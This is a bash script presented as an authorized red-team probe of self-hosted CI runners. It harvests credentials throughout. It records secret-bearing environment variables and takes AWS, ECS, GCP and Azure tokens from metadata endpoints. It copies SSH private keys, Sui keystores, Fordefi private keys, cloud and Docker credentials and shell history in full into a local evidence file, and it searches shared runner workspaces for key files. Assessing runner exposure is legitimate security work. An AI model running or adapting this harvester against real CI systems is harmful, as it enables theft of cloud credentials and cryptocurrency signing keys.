#!/usr/bin/env bash
# ember-runner-probe.sh
#
# Read-only CI runner credential-exposure probe for an authorized red-team
# exercise (Ember/Firefly self-hosted runner assessment).
#
# Behaviour:
#   * Reads local env, cloud metadata endpoints (link-local only), and common
#     credential files. Never modifies anything outside its own output file.
#   * Writes FULL evidence (env values, metadata JSON, file contents) to a
#     local file, mode 600.
#   * Prints ONLY lengths / max-8-char prefixes to stdout, so CI logs do not
#     contain real secrets.
#   * No network traffic to the public internet. Metadata endpoints only.
#   * Always exits 0 so a CI job is not failed by the probe itself.
#
# Output file: $PROBE_OUT, else $RUNNER_TEMP/ember-runner-probe-<ts>-<pid>.txt
# The shell wrapper for CI calls:  bash ember-runner-probe.sh || true

set -u

# HOME can be unset in minimal CI environments; resolve it from the passwd db.
if [ -z "${HOME:-}" ]; then
  HOME="$(getent passwd "$(id -u)" 2>/dev/null | cut -d: -f6)"
  [ -n "$HOME" ] || HOME=/root
  export HOME
fi

OUT="${PROBE_OUT:-${RUNNER_TEMP:-/tmp}/ember-runner-probe-$(date -u +%Y%m%dT%H%M%SZ)-$$.txt}"
umask 077
if ! { : >"$OUT"; } 2>/dev/null; then
  OUT="/tmp/ember-runner-probe-$$.txt"
  if ! { : >"$OUT"; } 2>/dev/null; then
    echo "probe: cannot create output file; exiting"
    exit 0
  fi
fi
chmod 600 "$OUT" 2>/dev/null || true

log()  { printf '%s\n' "$*" >>"$OUT"; }                       # file only
show() { printf '%s\n' "$*"; printf '%s\n' "$*" >>"$OUT"; }   # stdout + file; never secrets
have() { command -v "$1" >/dev/null 2>&1; }

# fp <value> -> "len=N prefix=<first 8 chars>" (control chars neutralized)
fp() {
  local v="${1:-}" p
  p=${v:0:8}
  p=$(printf '%s' "$p" | tr -c 'A-Za-z0-9+/=._:@-' '.')
  printf 'len=%d prefix=%s' "${#v}" "$p"
}

# jget <json> <key>  -- best-effort top-level JSON string/number extraction
jget() {
  local j="${1:-}" k="${2:-}"
  if have python3; then
    printf '%s' "$j" | python3 -c '
import json, sys
try:
    d = json.load(sys.stdin)
    v = d.get(sys.argv[1], "")
    if isinstance(v, (dict, list)):
        v = json.dumps(v)
    print(v)
except Exception:
    pass
' "$k" 2>/dev/null
  else
    printf '%s' "$j" | sed -n "s/.*\"${k}\"[[:space:]]*:[[:space:]]*\"\([^\"]*\)\".*/\1/p" | head -1
  fi
}

show "== 0. context =="
show "ts_utc=$(date -u +%Y-%m-%dT%H:%M:%SZ 2>/dev/null || true)"
show "user=$(id -un 2>/dev/null || true) uid=$(id -u 2>/dev/null || true) groups=$(id -Gn 2>/dev/null || true)"
show "host=$(hostname 2>/dev/null || true)"
show "os=$( (. /etc/os-release 2>/dev/null && printf '%s' "${PRETTY_NAME:-unknown}") || echo unknown)"
show "kernel=$(uname -sr 2>/dev/null || true)"
show "pwd=$(pwd 2>/dev/null || true)"
for k in GITHUB_ACTIONS GITHUB_EVENT_NAME GITHUB_REF GITHUB_BASE_REF GITHUB_HEAD_REF \
         GITHUB_REPOSITORY GITHUB_ACTOR RUNNER_OS RUNNER_ARCH RUNNER_NAME \
         RUNNER_TEMP RUNNER_WORKSPACE GITHUB_WORKSPACE; do
  show "$k=${!k:-}"
done

show "== 1. environment =="
log "all_env_names: $(env | cut -d= -f1 | sort | tr '\n' ' ')"
while IFS= read -r -d '' kv; do
  name="${kv%%=*}"
  val="${kv#*=}"
  case "$name" in
    AWS_*|FORDEFI_*|FORDEFI|KMS_*|PRIVATE_KEY|PRIVATE_KEY_*|*_SECRET|*_SECRET_*|*_TOKEN|*_TOKEN_*|\
    *_PASSWORD|*_API_KEY|*_APIKEY|*_PRIVATE_KEY|*_MNEMONIC|*_SEED|GITHUB_TOKEN|GH_TOKEN|GH_PAT|\
    NPM_TOKEN|NODE_AUTH_TOKEN|ACTIONS_RUNTIME_TOKEN|ACTIONS_ID_TOKEN_REQUEST_TOKEN|\
    ACTIONS_ID_TOKEN_REQUEST_URL|DOCKER_*|KUBE*|GOOGLE_*|GCP_*|AZURE_*|TF_*|TERRAFORM_*|SUI_*|\
    EMBER_*|BLUEFIN_*|*_RPC_URL|ETH_*|MAINNET_*|*_ACCESS_KEY|*_ACCESS_KEY_ID|*_SECRET_ACCESS_KEY|\
    *_SESSION_TOKEN|*_CREDENTIALS|*_PEM|*_KEY_FILE)
      log "env_raw: ${name}=${val}"
      show "env ${name} $(fp "$val")"
      ;;
  esac
done < <(env -0)

for k in AWS_REGION AWS_DEFAULT_REGION AWS_PROFILE AWS_ROLE_ARN AWS_WEB_IDENTITY_TOKEN_FILE \
         AWS_CONTAINER_CREDENTIALS_RELATIVE_URI AWS_CONTAINER_CREDENTIALS_FULL_URI \
         GOOGLE_APPLICATION_CREDENTIALS GOOGLE_CLOUD_PROJECT CLOUDSDK_CONFIG \
         FORDEFI_VAULT_ID FORDEFI_API_URL KMS_KEY_ID; do
  v="${!k:-}"
  if [ -n "$v" ]; then show "env_set $k=$v"; fi
done

show "== 2. cloud metadata =="
IMDS="http://169.254.169.254"
AWS_TOKEN=""
if have curl; then
  AWS_TOKEN=$(curl -sS --connect-timeout 1 --max-time 2 -X PUT \
    -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' \
    "$IMDS/latest/api/token" 2>/dev/null || true)
fi
if [ -n "$AWS_TOKEN" ]; then
  show "aws.imds.v2_token $(fp "$AWS_TOKEN")"
  log "aws.imds.v2_token_raw=$AWS_TOKEN"
else
  show "aws.imds.v2_token=none"
fi

aws_imds() {
  if [ -n "${AWS_TOKEN:-}" ]; then
    curl -sS --connect-timeout 1 --max-time 2 -H "X-aws-ec2-metadata-token: ${AWS_TOKEN}" \
      "$IMDS$1" 2>/dev/null || true
  else
    curl -sS --connect-timeout 1 --max-time 2 "$IMDS$1" 2>/dev/null || true
  fi
}

if have curl; then
  ROLES=$(aws_imds /latest/meta-data/iam/security-credentials/)
  if [ -n "$ROLES" ]; then
    show "aws.ec2.roles=$(printf '%s' "$ROLES" | tr '\n' ',' | sed 's/,$//')"
    log "aws.ec2.roles_raw=$ROLES"
    printf '%s\n' "$ROLES" | while IFS= read -r role; do
      [ -n "$role" ] || continue
      CREDS=$(aws_imds "/latest/meta-data/iam/security-credentials/$role")
      log "aws.ec2.creds[$role]=$CREDS"
      for key in AccessKeyId SecretAccessKey Token Expiration; do
        v=$(jget "$CREDS" "$key")
        if [ -n "$v" ]; then show "aws.ec2.creds.$role.$key $(fp "$v")"; fi
      done
    done
  else
    show "aws.ec2.roles=none"
  fi

  DOC=$(aws_imds /latest/dynamic/instance-identity/document)
  if [ -n "$DOC" ]; then
    log "aws.instance_identity=$DOC"
    acct=$(jget "$DOC" accountId)
    if [ -n "$acct" ]; then show "aws.account_id.tail4=${acct: -4} len=${#acct}"; fi
    show "aws.region=$(jget "$DOC" region)"
    show "aws.instance_id=$(jget "$DOC" instanceId)"
    show "aws.instance_type=$(jget "$DOC" instanceType)"
  fi

  if [ -n "${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI:-}" ]; then
    ECS=$(curl -sS --connect-timeout 1 --max-time 2 \
      "http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}" 2>/dev/null || true)
    log "ecs.creds_relative=$ECS"
    for key in AccessKeyId SecretAccessKey Token Expiration; do
      v=$(jget "$ECS" "$key")
      if [ -n "$v" ]; then show "ecs.creds.$key $(fp "$v")"; fi
    done
  fi

  if [ -n "${AWS_CONTAINER_CREDENTIALS_FULL_URI:-}" ]; then
    headers=()
    if [ -n "${AWS_CONTAINER_AUTHORIZATION_TOKEN:-}" ]; then
      headers=(-H "Authorization: ${AWS_CONTAINER_AUTHORIZATION_TOKEN}")
    fi
    if [ "${#headers[@]}" -gt 0 ]; then
      ECSF=$(curl -sS --connect-timeout 1 --max-time 2 "${headers[@]}" \
        "$AWS_CONTAINER_CREDENTIALS_FULL_URI" 2>/dev/null || true)
    else
      ECSF=$(curl -sS --connect-timeout 1 --max-time 2 \
        "$AWS_CONTAINER_CREDENTIALS_FULL_URI" 2>/dev/null || true)
    fi
    log "ecs.creds_full=$ECSF"
    for key in AccessKeyId SecretAccessKey Token Expiration; do
      v=$(jget "$ECSF" "$key")
      if [ -n "$v" ]; then show "ecs.full.$key $(fp "$v")"; fi
    done
  fi

  GCP_TOKEN=$(curl -sS --connect-timeout 1 --max-time 2 -H 'Metadata-Flavor: Google' \
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
    2>/dev/null || true)
  if [ -n "$GCP_TOKEN" ]; then
    log "gcp.token=$GCP_TOKEN"
    show "gcp.token.access_token $(fp "$(jget "$GCP_TOKEN" access_token)")"
    show "gcp.token.expires_in=$(jget "$GCP_TOKEN" expires_in)"
    GCP_PROJECT=$(curl -sS --connect-timeout 1 --max-time 2 -H 'Metadata-Flavor: Google' \
      "http://metadata.google.internal/computeMetadata/v1/project/project-id" 2>/dev/null || true)
    if [ -n "$GCP_PROJECT" ]; then show "gcp.project=$GCP_PROJECT"; fi
    GCP_EMAIL=$(curl -sS --connect-timeout 1 --max-time 2 -H 'Metadata-Flavor: Google' \
      "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email" \
      2>/dev/null || true)
    if [ -n "$GCP_EMAIL" ]; then show "gcp.service_account=$GCP_EMAIL"; fi
  else
    show "gcp.token=none"
  fi

  AZ_TOKEN=$(curl -sS --connect-timeout 1 --max-time 2 -H 'Metadata:true' \
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F" \
    2>/dev/null || true)
  if [ -n "$AZ_TOKEN" ]; then
    log "azure.token=$AZ_TOKEN"
    show "azure.token.access_token $(fp "$(jget "$AZ_TOKEN" access_token)")"
    show "azure.token.expires_on=$(jget "$AZ_TOKEN" expires_on)"
  else
    show "azure.token=none"
  fi
else
  show "curl=absent; metadata checks skipped"
fi

show "== 3. credential files =="
paths=(
  "${AWS_SHARED_CREDENTIALS_FILE:-$HOME/.aws/credentials}"
  "${AWS_CONFIG_FILE:-$HOME/.aws/config}"
  "$HOME/.config/gcloud/application_default_credentials.json"
  "$HOME/.config/gcloud/credentials.db"
  "$HOME/.config/gcloud/access_tokens.db"
  "$HOME/.config/gcloud/configurations/config_default"
  "$HOME/.sui/sui_config/client.yaml"
  "$HOME/.sui/sui_config/sui.keystore"
  "$HOME/.sui/sui_config/sui.aliases"
  "$HOME/.fordefi/private.pem"
  "$HOME/.config/fordefi/private.pem"
  "$HOME/fordefi/private.pem"
  "$HOME/.config/gh/hosts.yml"
  "$HOME/.netrc"
  "$HOME/.npmrc"
  "$HOME/.git-credentials"
  "$HOME/.docker/config.json"
  "$HOME/.kube/config"
  "$HOME/.config/terraform/credentials.tfrc.json"
  "$HOME/.terraform.d/credentials.tfrc.json"
  "$HOME/.ssh/id_rsa"
  "$HOME/.ssh/id_ed25519"
  "$HOME/.ssh/id_ecdsa"
  "$HOME/.ssh/config"
  "$HOME/.bash_history"
  "$HOME/.zsh_history"
  "$HOME/.env"
)
if [ -n "${GOOGLE_APPLICATION_CREDENTIALS:-}" ]; then paths+=("$GOOGLE_APPLICATION_CREDENTIALS"); fi
if [ -n "${AWS_WEB_IDENTITY_TOKEN_FILE:-}" ]; then paths+=("$AWS_WEB_IDENTITY_TOKEN_FILE"); fi
if [ -n "${GITHUB_WORKSPACE:-}" ]; then
  paths+=("$GITHUB_WORKSPACE/.env" "$GITHUB_WORKSPACE/.env.local" \
          "$GITHUB_WORKSPACE/.env.production" "$GITHUB_WORKSPACE/.env.mainnet")
fi

for p in "${paths[@]}"; do
  [ -n "$p" ] || continue
  if [ -e "$p" ]; then
    if [ -f "$p" ] && [ -r "$p" ]; then
      sz=$(wc -c <"$p" 2>/dev/null | tr -d ' ')
      h=$(head -c 8 "$p" 2>/dev/null | tr -c 'A-Za-z0-9+/=._:@-' '.')
      mode=$(stat -c %a "$p" 2>/dev/null || echo '?')
      show "file $p size=$sz mode=$mode head8=$h"
      log "----- BEGIN FILE $p -----"
      cat "$p" >>"$OUT" 2>/dev/null
      log ""
      log "----- END FILE $p -----"
    else
      show "file $p exists but unreadable or not a regular file"
    fi
  fi
done

if [ -n "${HOME:-}" ] && [ -d "$HOME" ]; then
  found=$(find "$HOME" -maxdepth 4 -type f \
    \( -name 'credentials' -o -name '*.pem' -o -name '*.key' -o -name 'sui.keystore' \
       -o -name 'client.yaml' -o -name '.env' -o -name '.env.*' -o -name 'private.pem' \) \
    -readable 2>/dev/null \
    | grep -v -E '/(node_modules|\.cache/yarn|\.rustup|\.cargo/registry|\.nvm|sdkman)/' \
    | head -40)
  if [ -n "$found" ]; then
    printf '%s\n' "$found" | while IFS= read -r f; do
      [ -n "$f" ] || continue
      sz=$(wc -c <"$f" 2>/dev/null | tr -d ' ')
      show "found $f size=$sz"
    done
    log "found_files_full: $found"
  fi
fi

if [ -n "${GITHUB_WORKSPACE:-}" ]; then
  show "workspace=$GITHUB_WORKSPACE"
  work_exec=$(dirname "$GITHUB_WORKSPACE" 2>/dev/null || true)
  work_root=$(dirname "$work_exec" 2>/dev/null || true)
  if [ -n "$work_root" ] && [ -d "$work_root" ]; then
    show "runner_work_root=$work_root"
    show "runner_work_dirs=$(ls -1 "$work_root" 2>/dev/null | head -50 | tr '\n' ',' | cut -c1-500)"
    shared=$(find "$work_root" -maxdepth 4 -type f \
      \( -name '.env' -o -name '.env.*' -o -name '*.pem' -o -name 'sui.keystore' \) \
      -readable 2>/dev/null | grep -v '/node_modules/' | head -20)
    if [ -n "$shared" ]; then
      printf '%s\n' "$shared" | while IFS= read -r f; do
        show "shared_workspace_file $f"
      done
    fi
  fi
fi

show "== 4. runner context =="
if [ -S /var/run/docker.sock ]; then show "docker_socket=present"; else show "docker_socket=absent"; fi
if sudo -n true 2>/dev/null; then show "sudo_nopasswd=yes"; else show "sudo_nopasswd=no"; fi
show "tools curl=$(have curl && echo y || echo n) wget=$(have wget && echo y || echo n) python3=$(have python3 && echo y || echo n) node=$(have node && echo y || echo n) aws=$(have aws && echo y || echo n) gcloud=$(have gcloud && echo y || echo n) kubectl=$(have kubectl && echo y || echo n) docker=$(have docker && echo y || echo n)"
show "ps_users=$(ps -eo user= 2>/dev/null | sort -u | tr '\n' ',' | cut -c1-300)"
if have docker; then
  show "docker_ps=$(docker ps --format '{{.Names}}' 2>/dev/null | head -20 | tr '\n' ',' | cut -c1-500)"
fi

show "== done =="
show "evidence_file=$OUT"
exit 0
